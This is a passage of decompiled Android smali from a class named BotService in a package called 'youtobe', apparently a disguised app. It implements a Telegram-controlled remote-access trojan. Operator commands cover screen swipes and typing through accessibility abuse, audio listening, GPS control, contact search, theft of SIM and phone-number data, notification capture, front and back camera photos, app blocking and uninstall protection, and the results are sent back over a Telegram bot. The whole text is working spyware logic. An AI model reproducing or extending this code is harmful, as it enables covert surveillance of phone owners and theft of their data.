    if-ge v2, v8, :cond_165

    .line 1187
    :try_start_15f
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_164
    .catch Ljava/lang/Exception; {:try_start_15f .. :try_end_164} :catch_17cb

    return-void

    .line 1191
    :cond_165
    :try_start_165
    array-length v2, v0

    const/4 v12, 0x5

    if-lt v2, v12, :cond_170

    aget-object v2, v0, v8

    invoke-static {v2}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v2

    goto :goto_172

    :cond_170
    const/16 v2, 0x12c

    .line 1192
    :goto_172
    aget-object v4, v0, v49

    .line 1193
    invoke-static {v4}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v4

    aget-object v5, v0, v44

    invoke-static {v5}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v5

    const/16 v48, 0x2

    aget-object v6, v0, v48

    .line 1194
    invoke-static {v6}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v6

    const/4 v7, 0x3

    aget-object v0, v0, v7

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    .line 1192
    invoke-static {v4, v5, v6, v0, v2}, Lcom/youtobe/app/MyAccessibilityService;->swipe(IIIII)Z

    move-result v0

    .line 1195
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_198

    const-string v0, "\ud83d\udc49 Swipe \u2705"

    goto :goto_19a

    :cond_198
    const-string v0, "\u274c Swipe fail \u2014 Accessibility ON?"

    :goto_19a
    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_19d
    .catch Ljava/lang/Exception; {:try_start_165 .. :try_end_19d} :catch_19e

    return-void

    .line 1197
    :catch_19e
    :try_start_19e
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_15d1

    .line 1201
    :cond_1a5
    const-string v12, "/scroll"

    invoke-virtual {v10, v12}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v12
    :try_end_1ab
    .catch Ljava/lang/Exception; {:try_start_19e .. :try_end_1ab} :catch_17cb

    const-string v8, ""

    if-nez v12, :cond_1764

    :try_start_1af
    const-string v12, "/scroll "

    invoke-virtual {v10, v12}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v12

    if-eqz v12, :cond_1b9

    goto/16 :goto_1764

    .line 1209
    :cond_1b9
    const-string v12, "/type "

    invoke-virtual {v10, v12}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v12

    move/from16 v16, v12

    if-nez v16, :cond_1739

    const-string v12, "/write "

    invoke-virtual {v10, v12}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v12

    if-eqz v12, :cond_1cd

    goto/16 :goto_1739

    .line 1216
    :cond_1cd
    const-string v12, "/key "

    invoke-virtual {v10, v12}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v12

    if-eqz v12, :cond_1fe

    const/4 v12, 0x5

    .line 1217
    invoke-virtual {v10, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1218
    invoke-static {v0}, Lcom/youtobe/app/MyAccessibilityService;->globalAction(Ljava/lang/String;)Z

    move-result v2

    .line 1219
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_1f8

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v9}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " \u2705"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_1fa

    .line 1220
    :cond_1f8
    const-string v0, "\u274c Key fail \u2014 /key back | home | recents | notifications | quicksettings"

    .line 1219
    :goto_1fa
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1224
    :cond_1fe
    const-string v9, "/listen"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    const/16 v12, 0xa

    if-nez v9, :cond_170d

    const-string v9, "/listen "

    invoke-virtual {v10, v9}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v9

    if-nez v9, :cond_170d

    const-string v9, "\ud83c\udf99 Listen"

    .line 1225
    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-eqz v9, :cond_21a

    goto/16 :goto_170d

    .line 1235
    :cond_21a
    const-string v9, "/use"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16c9

    const-string v9, "/use "

    invoke-virtual {v10, v9}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v9

    if-eqz v9, :cond_22c

    goto/16 :goto_16c9

    .line 1250
    :cond_22c
    const-string v9, "/all"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16bc

    const-string v9, "/everyone"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16bc

    const-string v9, "\ud83c\udf10 All devices"

    .line 1251
    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-eqz v9, :cond_246

    goto/16 :goto_16bc

    .line 1258
    :cond_246
    const-string v9, "/connected-device"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b8

    const-string v9, "/connected_device"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b8

    const-string v9, "/devices"

    .line 1259
    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b8

    const-string v9, "/device"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b8

    const-string v9, "Connected Device"

    .line 1260
    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-nez v9, :cond_16b8

    const-string v9, "\ud83d\udcf1 Devices"

    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-eqz v9, :cond_278

    goto/16 :goto_16b8

    .line 1265
    :cond_278
    const-string v9, "/url"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b4

    const-string v9, "/weburl"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b4

    const-string v9, "/geturl"

    invoke-virtual {v10, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-nez v9, :cond_16b4

    const-string v9, "\ud83c\udf10 URL"

    .line 1266
    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-nez v9, :cond_16b4

    const-string v9, "Web URL"

    invoke-virtual {v0, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-eqz v9, :cond_2a2

    goto/16 :goto_16b4

    .line 1270
    :cond_2a2
    const-string v9, "/seturl"

    invoke-virtual {v10, v9}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v9

    if-nez v9, :cond_166c

    const-string v9, "/webhook"

    invoke-virtual {v10, v9}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v9

    if-eqz v9, :cond_2b4

    goto/16 :goto_166c

    .line 1285
    :cond_2b4
    const-string v9, "/settoken"

    invoke-virtual {v10, v9}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v9

    if-eqz v9, :cond_324

    .line 1286
    const-string v2, "(?i)^/settoken"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1287
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_30a

    const-string v2, ":"

    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-nez v2, :cond_2d5

    goto :goto_30a

    .line 1293
    :cond_2d5
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 1294
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v3

    invoke-static {v0, v3}, Lcom/youtobe/app/Config;->setActiveCredentials(Ljava/lang/String;Ljava/lang/String;)V

    .line 1295
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, " \u2192 "

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1296
    invoke-static {v0}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, ")\n\u267b\ufe0f Notun token diye reconnect hocche..."

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 1295
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1297
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->reloadBot()V

    return-void

    .line 1288
    :cond_30a
    :goto_30a
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v7}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1290
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1288
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1300
    :cond_324
    const-string v5, "/setuser"

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_37c

    .line 1301
    const-string v2, "(?i)^/setuser"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1302
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_366

    const-string v2, "\\d{4,}"

    invoke-virtual {v0, v2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v2

    if-nez v2, :cond_345

    goto :goto_366

    .line 1307
    :cond_345
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2, v0}, Lcom/youtobe/app/Config;->setActiveCredentials(Ljava/lang/String;Ljava/lang/String;)V

    .line 1308
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v15}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u267b\ufe0f Ei id theke command ashbe."

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1310
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->reloadBot()V

    return-void

    .line 1303
    :cond_366
    :goto_366
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1304
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1303
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1313
    :cond_37c
    const-string v5, "/setpass"

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-nez v5, :cond_160f

    const-string v5, "/uninstallpass"

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_38e

    goto/16 :goto_160f

    .line 1333
    :cond_38e
    const-string v5, "/adddevice"

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_3ad

    .line 1335
    const-string v2, "(?i)^/adddevice"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1336
    const-string v2, "\\s*\\|\\s*"

    invoke-virtual {v0, v2}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    .line 1337
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u26d4 /adddevice nei\nBot token / user id app er vitorei thake (auto).\nChange korte: /settoken <token> \u00b7 /setuser <id>"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1342
    :cond_3ad
    const-string v5, "/removedevice"

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_3ed

    .line 1343
    const-string v2, "(?i)^/removedevice"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1344
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_3cd

    .line 1345
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcf1 Format: /removedevice <device id>\n/devices theke id dekhen"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1348
    :cond_3cd
    invoke-static {}, Lcom/youtobe/app/Config;->activeId()Ljava/lang/String;

    move-result-object v2

    .line 1349
    invoke-static {v0}, Lcom/youtobe/app/Config;->removeDevice(Ljava/lang/String;)Z

    move-result v3

    .line 1350
    iget-object v4, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v3, :cond_3dc

    const-string v5, "\ud83d\uddd1\ufe0f Device remove kora holo"

    goto :goto_3de

    :cond_3dc
    const-string v5, "\u274c Remove holo na (last device remove jay na)"

    :goto_3de
    invoke-virtual {v4, v5}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    if-eqz v3, :cond_15d1

    .line 1351
    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_15d1

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->reloadBot()V

    return-void

    .line 1354
    :cond_3ed
    const-string v5, "/gps on"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_160a

    const-string v5, "/gpson"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_160a

    const-string v5, "/location on"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_160a

    const-string v5, "GPS ON"

    .line 1355
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_411

    move/from16 v4, v44

    goto/16 :goto_160b

    .line 1359
    :cond_411
    const-string v5, "/gps off"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1605

    const-string v5, "/gpsoff"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1605

    const-string v5, "/location off"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1605

    const-string v5, "GPS OFF"

    .line 1360
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_435

    move/from16 v2, v49

    goto/16 :goto_1606

    .line 1364
    :cond_435
    const-string v5, "/block "

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-nez v5, :cond_15ee

    const-string v5, "/blocklist"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_447

    goto/16 :goto_15ee

    .line 1369
    :cond_447
    const-string v5, "/unblock "

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    const/16 v6, 0x9

    if-eqz v5, :cond_45f

    .line 1370
    invoke-virtual {v0, v6}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    move/from16 v2, v49

    invoke-direct {v1, v0, v2}, Lcom/youtobe/app/BotService;->blockApp(Ljava/lang/String;Z)V

    return-void

    .line 1374
    :cond_45f
    const-string v5, "/soundoff"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "/sound off"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "/mute"

    .line 1375
    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "/silent"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "Mute"

    .line 1376
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "Sound OFF"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_15e9

    const-string v5, "\ud83d\udd07"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_499

    goto/16 :goto_15e9

    .line 1380
    :cond_499
    const-string v5, "/sound"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e4

    const-string v5, "/sound on"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e4

    const-string v5, "/unmute"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e4

    const-string v5, "/loud"

    .line 1381
    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15e4

    const-string v5, "\ud83d\udd0a"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_4c5

    move/from16 v4, v44

    goto/16 :goto_15e5

    .line 1385
    :cond_4c5
    const-string v5, "/contact "

    invoke-virtual {v10, v5}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_4df

    .line 1386
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v6}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->searchContacts(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1389
    :cond_4df
    const-string v5, "/ip"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_4f2

    .line 1390
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83c\udf10 IP ber korchi..."

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1391
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendIp()V

    return-void

    .line 1394
    :cond_4f2
    const-string v5, "/siminfo"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15d2

    const-string v5, "/sim"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15d2

    const-string v5, "/sims"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15d2

    const-string v5, "/simnumber"

    .line 1395
    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15d2

    const-string v5, "/mobilenumber"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15d2

    const-string v5, "\ud83d\udcf6"

    .line 1396
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_524

    goto/16 :goto_15d2

    .line 1401
    :cond_524
    const-string v5, "/notoff"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_15ae

    const-string v5, "Notif OFF"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_15ae

    const-string v5, "Notification Off"

    .line 1402
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_15ae

    const-string v5, "\ud83d\udd15"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_546

    goto/16 :goto_15ae

    .line 1412
    :cond_546
    const-string v5, "/noton"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_157e

    const-string v5, "Notif ON"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_157e

    const-string v5, "Notification On"

    .line 1413
    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_560

    goto/16 :goto_157e

    .line 1425
    :cond_560
    const-string v5, "/notifs"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1574

    const-string v5, "\ud83d\udd14 Notifications"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_1574

    const-string v5, "/notifications"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_57a

    goto/16 :goto_1574

    .line 1429
    :cond_57a
    const-string v5, "/info"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1566

    const-string v5, "/info"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-nez v5, :cond_1566

    const-string v5, "\ud83d\udcca Info"

    invoke-virtual {v0, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v5

    if-eqz v5, :cond_594

    goto/16 :goto_1566

    .line 1434
    :cond_594
    const-string v5, "/status"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5
    :try_end_59a
    .catch Ljava/lang/Exception; {:try_start_1af .. :try_end_59a} :catch_17cb

    const-string v7, "\n"

    const-wide/16 v29, 0x3e8

    const-wide/16 v37, 0x0

    if-nez v5, :cond_1488

    :try_start_5a2
    const-string v5, "/botstatus"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_5ac

    goto/16 :goto_1488

    .line 1452
    :cond_5ac
    const-string v5, "/reconnect"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_147c

    const-string v5, "/restartbot"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_5c0

    move/from16 v4, v44

    goto/16 :goto_147d

    .line 1460
    :cond_5c0
    const-string v5, "/frontpic"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1477

    const-string v5, "/frontphoto"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_5d4

    move/from16 v4, v44

    goto/16 :goto_1478

    .line 1464
    :cond_5d4
    const-string v5, "/backpic"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-nez v5, :cond_1472

    const-string v5, "/backphoto"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_5e6

    goto/16 :goto_1472

    .line 1468
    :cond_5e6
    const-string v5, "/front-camera"

    invoke-virtual {v10, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

